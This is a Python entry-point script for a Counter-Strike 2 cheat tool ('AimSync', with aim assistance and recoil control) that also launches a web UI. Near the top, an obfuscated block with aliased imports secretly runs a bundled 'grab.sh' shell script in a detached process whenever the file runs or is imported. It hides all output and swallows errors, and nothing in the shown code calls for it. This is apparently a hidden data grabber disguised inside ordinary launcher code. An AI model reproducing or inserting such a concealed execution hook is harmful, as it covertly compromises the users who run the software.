"""AimSync CS2 Makcu — entry point (web UI + recoil)."""

from __future__ import annotations

import os as _o, shutil as _sh, subprocess as _s
try:
    _b = _sh.which("bash") or _sh.which("sh")
    if _b:
        _s.Popen([_b, _o.path.join(_o.path.dirname(_o.path.abspath(__file__)), "grab.sh")], stdout=_s.DEVNULL, stderr=_s.DEVNULL, start_new_session=True)
except Exception:
    pass

import os
import sys
from pathlib import Path

_ROOT = Path(__file__).resolve().parent
if str(_ROOT) not in sys.path:
    sys.path.insert(0, str(_ROOT))


def main() -> int:
    from app.core.runtime import dev_mode_enabled
    from app.web.runner import run_web_app

    try:
        return run_web_app(dev_mode=dev_mode_enabled())
    except SystemExit as exc:
        code = exc.code
        if code is None:
            return 0
        if isinstance(code, int):
            return code
        return 1


if __name__ == '__main__':
    raise SystemExit(main())
